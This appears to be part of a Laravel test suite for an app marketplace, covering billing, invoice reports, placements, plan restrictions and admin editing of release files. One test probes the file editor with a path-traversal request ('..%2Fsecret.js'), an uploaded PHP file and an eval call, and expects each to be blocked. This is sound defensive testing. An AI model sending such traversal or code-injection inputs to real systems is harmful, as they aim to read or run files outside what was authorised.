        $as()->deleteJson("/api/marketplace/installations/{$installation->id}")->assertOk();
        Http::assertSent(fn ($request) => $request->method() === 'DELETE' && str_contains($request->url(), 'subscriptions/sub_9'));
        $this->assertDatabaseMissing('marketplace_installations', ['id' => $installation->id]);
    }

    public function test_invoice_reports_add_up_in_the_database_for_every_open_invoice(): void
    {
        [, $organization] = $this->workspace('Report Co');
        app(TenantContext::class)->set($organization, OrganizationRole::Owner);
        $zaid = Party::create(['type' => 'company', 'company_name' => 'Zaid', 'name' => 'Zaid']);
        $amal = Party::create(['type' => 'company', 'company_name' => 'Amal', 'name' => 'Amal']);

        $invoice = fn (string $number, Party $party, string $dueOffset, string $balance, string $currency = 'ILS') => FinancialDocument::create([
            'kind' => 'sale_invoice', 'number' => $number, 'party_id' => $party->id, 'status' => 'issued', 'issue_date' => now()->subDays(100)->toDateString(),
            'due_date' => now()->modify($dueOffset)->toDateString(), 'currency' => $currency, 'total' => $balance, 'paid_total' => '0', 'balance_due' => $balance, 'credit_total' => '0',
        ]);

        $invoice('S-1', $zaid, '+5 days', '100');
        $invoice('S-2', $zaid, '-10 days', '200');
        $invoice('S-3', $amal, '-45 days', '300');
        $invoice('S-4', $amal, '-200 days', '400');
        $invoice('S-5', $amal, '-10 days', '50', 'USD');

        for ($i = 0; $i < 5100; $i++) {
            $rows[] = ['organization_id' => $organization->id, 'kind' => 'sale_invoice', 'number' => 'B-'.$i, 'party_id' => $zaid->id, 'status' => 'issued', 'issue_date' => now()->toDateString(), 'due_date' => now()->toDateString(), 'currency' => 'EUR', 'total' => 1, 'paid_total' => 0, 'balance_due' => 1, 'credit_total' => 0, 'created_at' => now(), 'updated_at' => now()];
        }
        foreach (array_chunk($rows, 500) as $chunk) {
            FinancialDocument::withoutGlobalScopes()->insert($chunk);
        }

        $gateway = app(MarketplaceGatewayService::class);
        $call = fn (string $method, array $args = []) => (new ReflectionMethod($gateway, $method))->invoke($gateway, ...$args);

        $aging = $call('aging')['currencies'];
        $this->assertEquals([100.0, 200.0, 300.0, 0.0, 400.0], $aging['ILS']['buckets']);
        $this->assertEquals(1000.0, $aging['ILS']['total']);
        $this->assertEquals([0.0, 50.0, 0.0, 0.0, 0.0], $aging['USD']['buckets']);
        $this->assertEquals(5100.0, $aging['EUR']['total']);

        $debtors = $call('debtors')['currencies'];
        $this->assertSame(['name' => 'Amal', 'outstanding' => 700.0], $debtors['ILS'][0]);
        $this->assertSame(['name' => 'Zaid', 'outstanding' => 300.0], $debtors['ILS'][1]);

        $csv = $call('export')['csv'];
        $this->assertStringContainsString('ILS,"Amal",700.00', $csv);
        $this->assertStringContainsString('EUR,"Zaid",5100.00', $csv);

        $summary = $call('salesSummary', [['days' => 365]]);
        $this->assertSame(5105, $summary['count']);
        $this->assertSame('5100.0000', $summary['by_currency']['EUR']['total']);
    }

    public function test_a_trial_cannot_be_restarted_by_uninstalling_and_installing_again(): void
    {
        $tool = $this->liveTool($this->platformAdmin());
        [$owner, $organization] = $this->workspace('Trial Co');
        $as = fn () => $this->actingAs($owner)->withSession([OrganizationAccess::SESSION_KEY => $organization->id]);

        $as()->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'pro', 'cycle' => 'monthly'])->assertCreated();
        $this->assertNotNull(MarketplaceInstallation::query()->sole()->trial_ends_at);

        $as()->deleteJson('/api/marketplace/installations/'.MarketplaceInstallation::query()->sole()->id)->assertOk();
        $as()->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'pro', 'cycle' => 'monthly'])->assertCreated()->assertJsonPath('status', 'pending_payment');
        $this->assertNull(MarketplaceInstallation::query()->sole()->trial_ends_at);
    }

    public function test_card_payment_is_refused_when_stripe_is_not_configured(): void
    {
        config(['billing.enabled' => false]);
        $tool = $this->liveTool($this->platformAdmin());
        [$owner, $organization] = $this->workspace('No Card Co');

        $this->actingAs($owner)->withSession([OrganizationAccess::SESSION_KEY => $organization->id])
            ->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'lifetime', 'method' => 'card'])->assertStatus(422)->assertJsonValidationErrors('method');
    }

    public function test_admin_edits_release_files_into_a_new_checked_version_and_old_one_is_untouched(): void
    {
        $admin = $this->platformAdmin();
        $tool = $this->liveTool($admin);
        $release = $tool->releases()->first();

        $files = $this->actingAs($admin)->getJson("/admin/marketplace/releases/{$release->id}/files")->assertOk()->json('files');
        $this->assertContains('manifest.json', array_column($files, 'path'));
        $entry = (string) ($release->manifest['entrypoint'] ?? '');
        $this->actingAs($admin)->getJson("/admin/marketplace/releases/{$release->id}/file?path=".urlencode($entry))->assertOk()->assertJsonStructure(['content']);
        $this->actingAs($admin)->getJson("/admin/marketplace/releases/{$release->id}/file?path=..%2Fsecret.js")->assertStatus(422);

        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/edit", ['changes' => ['dist/new.php' => '<?php echo 1;']])->assertStatus(422);
        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/edit", ['changes' => ['dist/helper.js' => 'eval("1")']])->assertStatus(201);
        $this->assertSame('failed', MarketplaceRelease::query()->latest('id')->first()->status);

        $this->actingAs($admin)->postJson("/admin/marketplace/releases/{$release->id}/edit", ['changes' => ['dist/helper.js' => 'export const ok = 1;'], 'version' => '9.9.9'])->assertStatus(201);
        $new = MarketplaceRelease::query()->where('version', '9.9.9')->sole();
        $this->assertSame('9.9.9', $new->manifest['version']);
        $this->assertContains('dist/helper.js', array_column($this->actingAs($admin)->getJson("/admin/marketplace/releases/{$new->id}/files")->json('files'), 'path'));
        $this->assertSame('live', $release->fresh()->status);
        $this->assertNotContains('dist/helper.js', array_column($this->actingAs($admin)->getJson("/admin/marketplace/releases/{$release->id}/files")->json('files'), 'path'));
    }

    public function test_tool_appears_where_an_admin_places_it_and_vanishes_when_removed(): void
    {
        $admin = $this->platformAdmin();
        $tool = $this->liveTool($admin);
        [$owner, $organization] = $this->workspace('Slot Co');
        $as = fn () => $this->actingAs($owner)->withSession([OrganizationAccess::SESSION_KEY => $organization->id]);
        $payload = ['name_en' => 'Smart Collections', 'systems' => ['crm'], 'currency' => 'USD', 'license_scope' => 'workspace', 'visibility' => 'public', 'plans' => [['key' => 'free', 'name_en' => 'Free', 'billing_type' => 'free', 'feature_keys' => ['reminders']]]];

        $as()->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'free'])->assertCreated();
        $as()->getJson('/api/marketplace/placements?path=/app')->assertOk()->assertJsonCount(0, 'data');
        $as()->getJson('/api/marketplace/placements?path=/app/reports')->assertOk()->assertJsonCount(0, 'data');

        $this->actingAs($admin)->putJson("/admin/marketplace/tools/{$tool->id}", $payload + ['enabled_placements' => [['slot' => 'dashboard.widget', 'position' => 'top']]])->assertOk();
        $as()->getJson('/api/marketplace/placements?path=/app')->assertJsonPath('data.0.position', 'top');
        $as()->getJson('/api/marketplace/placements?path=/app')->assertOk()->assertJsonCount(1, 'data')->assertJsonPath('data.0.installation_id', MarketplaceInstallation::query()->sole()->id);
        $as()->getJson('/api/marketplace')->assertOk()->assertJsonPath('data.tools.0.placements.0.slot', 'dashboard.widget')->assertJsonPath('data.tools.0.placements.0.path', '/app');
        $this->actingAs($admin)->putJson("/admin/marketplace/tools/{$tool->id}", $payload + ['enabled_placements' => [['slot' => 'dashboard.widget', 'position' => 'bottom'], ['slot' => 'site.global', 'position' => 'button']]])->assertOk();
        $as()->getJson('/api/marketplace/placements?path=/app/invoices/9/edit')->assertOk()->assertJsonCount(1, 'data')->assertJsonPath('data.0.slot', 'site.global');
        $as()->getJson('/api/marketplace/placements?path=/app')->assertOk()->assertJsonCount(2, 'data');
        $this->actingAs($admin)->putJson("/admin/marketplace/tools/{$tool->id}", $payload + ['enabled_placements' => [['slot' => 'nope', 'position' => 'top']]])->assertStatus(422);
        $this->actingAs($admin)->putJson("/admin/marketplace/tools/{$tool->id}", $payload + ['enabled_placements' => [['slot' => 'site.global', 'position' => 'sideways']]])->assertStatus(422);

        $this->actingAs($admin)->putJson("/admin/marketplace/tools/{$tool->id}", $payload + ['enabled_placements' => []])->assertOk();
        $as()->getJson('/api/marketplace/placements?path=/app')->assertOk()->assertJsonCount(0, 'data');
        $as()->getJson('/api/marketplace')->assertOk()->assertJsonCount(0, 'data.tools.0.placements');

        $this->actingAs($admin)->putJson("/admin/marketplace/tools/{$tool->id}", $payload + ['enabled_placements' => [['slot' => 'dashboard.widget', 'position' => 'bottom']]])->assertOk();
        $as()->getJson('/api/marketplace/placements?path=/app')->assertOk()->assertJsonCount(1, 'data');
        MarketplaceInstallation::query()->sole()->forceFill(['enabled' => false])->save();
        $as()->getJson('/api/marketplace/placements?path=/app')->assertOk()->assertJsonCount(0, 'data');
    }

    public function test_admin_has_separate_pages_for_the_library_a_tool_and_the_file_editor(): void
    {
        $admin = $this->platformAdmin();
        $tool = $this->liveTool($admin);
        $release = $tool->releases()->first();

        $this->actingAs($admin)->get('/admin/marketplace')->assertOk()->assertInertia(fn ($page) => $page->component('Admin/Marketplace'));
        $this->actingAs($admin)->get("/admin/marketplace/tools/{$tool->id}")->assertOk()->assertInertia(fn ($page) => $page->component('Admin/MarketplaceTool')->where('toolId', $tool->id));
        $this->actingAs($admin)->get('/admin/marketplace/guide')->assertOk()->assertInertia(fn ($page) => $page->component('Admin/MarketplaceGuide')->has('placements')->has('positions'));
        $starter = $this->actingAs($admin)->get('/admin/marketplace/starter.zip')->assertOk();
        $path = tempnam(sys_get_temp_dir(), 'starter').'.zip';
        file_put_contents($path, $starter->baseResponse->getFile()->getContent());
        $this->assertSame([], app(MarketplacePackageInspector::class)->inspect($path)['errors']);
        $this->actingAs($admin)->get("/admin/marketplace/releases/{$release->id}/editor")->assertOk()->assertInertia(fn ($page) => $page->component('Admin/MarketplaceEditor')->where('release.id', $release->id)->has('files'));
    }

    public function test_store_badge_counts_installed_tools_that_have_a_newer_published_version(): void
    {
        $admin = $this->platformAdmin();
        $tool = $this->liveTool($admin);
        [$owner, $organization] = $this->workspace('Badge Co');
        $as = fn () => $this->actingAs($owner)->withSession([OrganizationAccess::SESSION_KEY => $organization->id]);

        $as()->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'free'])->assertCreated();
        $service = app(MarketplaceInstallService::class);
        $this->assertSame(0, $service->updatesCount($organization->id));

        MarketplaceInstallation::query()->sole()->forceFill(['version' => '0.0.1'])->save();
        $this->assertSame(1, $service->updatesCount($organization->id));
        $this->assertSame(0, $service->updatesCount($organization->id + 999));
    }

    public function test_a_tool_can_be_limited_to_certain_account_subscription_plans(): void
    {
        $admin = $this->platformAdmin();
        $tool = $this->liveTool($admin);
        [$owner, $organization] = $this->workspace('Plan Co');
        $payload = ['name_en' => 'Smart Collections', 'systems' => ['crm'], 'currency' => 'USD', 'license_scope' => 'workspace', 'visibility' => 'public', 'plans' => [['key' => 'free', 'name_en' => 'Free', 'billing_type' => 'free', 'feature_keys' => ['reminders']]]];

        $this->actingAs($admin)->putJson("/admin/marketplace/tools/{$tool->id}", $payload + ['access' => 'plans'])->assertStatus(422);
        $this->actingAs($admin)->putJson("/admin/marketplace/tools/{$tool->id}", $payload + ['access' => 'plans', 'allowed_account_plans' => ['not-a-plan']])->assertStatus(422);
        $this->actingAs($admin)->putJson("/admin/marketplace/tools/{$tool->id}", $payload + ['access' => 'plans', 'allowed_account_plans' => ['starter']])->assertOk();

        $this->assertFalse($tool->fresh()->isAvailableTo($organization->id));
        $this->actingAs($owner)->withSession([OrganizationAccess::SESSION_KEY => $organization->id])->getJson('/api/marketplace')->assertOk()
            ->assertJsonPath('data.tools.0.locked', true)->assertJsonPath('data.tools.0.lock_reason', 'plans')->assertJsonPath('data.tools.0.required_plans.0', 'Starter');

        BillingAccount::query()->create(['organization_id' => $organization->id, 'billing_source' => 'manual', 'plan_key' => 'starter', 'status' => 'active']);
        $this->assertTrue($tool->fresh()->isAvailableTo($organization->id));

        BillingAccount::query()->where('organization_id', $organization->id)->update(['plan_key' => 'business']);
        $this->assertFalse($tool->fresh()->isAvailableTo($organization->id));
    }

    public function test_restricting_a_tool_switches_it_off_for_workspaces_that_already_installed_it(): void
    {
        $admin = $this->platformAdmin();
        $tool = $this->liveTool($admin);
        [$owner, $organization] = $this->workspace('Locked Co');
        $as = fn () => $this->actingAs($owner)->withSession([OrganizationAccess::SESSION_KEY => $organization->id]);
        $payload = ['name_en' => 'Smart Collections', 'systems' => ['crm'], 'currency' => 'USD', 'license_scope' => 'workspace', 'visibility' => 'public', 'plans' => [['key' => 'free', 'name_en' => 'Free', 'billing_type' => 'free', 'feature_keys' => ['reminders']]]];

        $as()->postJson("/api/marketplace/tools/{$tool->id}/subscribe", ['plan' => 'free'])->assertCreated();
        $installation = MarketplaceInstallation::query()->sole();
        $this->assertTrue($installation->isUsable());
        $as()->postJson("/api/marketplace/installations/{$installation->id}/launch")->assertOk();

        $this->actingAs($admin)->putJson("/admin/marketplace/tools/{$tool->id}", $payload + ['access' => 'plans', 'allowed_account_plans' => ['business']])->assertOk();
        BillingAccount::query()->create(['organization_id' => $organization->id, 'billing_source' => 'manual', 'plan_key' => 'starter', 'status' => 'active']);

        $this->assertFalse($installation->fresh()->isUsable());
        $as()->postJson("/api/marketplace/installations/{$installation->id}/launch")->assertForbidden();
        $as()->getJson('/api/marketplace')->assertOk()->assertJsonPath('data.tools.0.installation.locked', true)->assertJsonPath('data.tools.0.current_plan', 'Starter');

        BillingAccount::query()->where('organization_id', $organization->id)->update(['plan_key' => 'business']);
        $this->assertTrue($installation->fresh()->isUsable());
    }
}
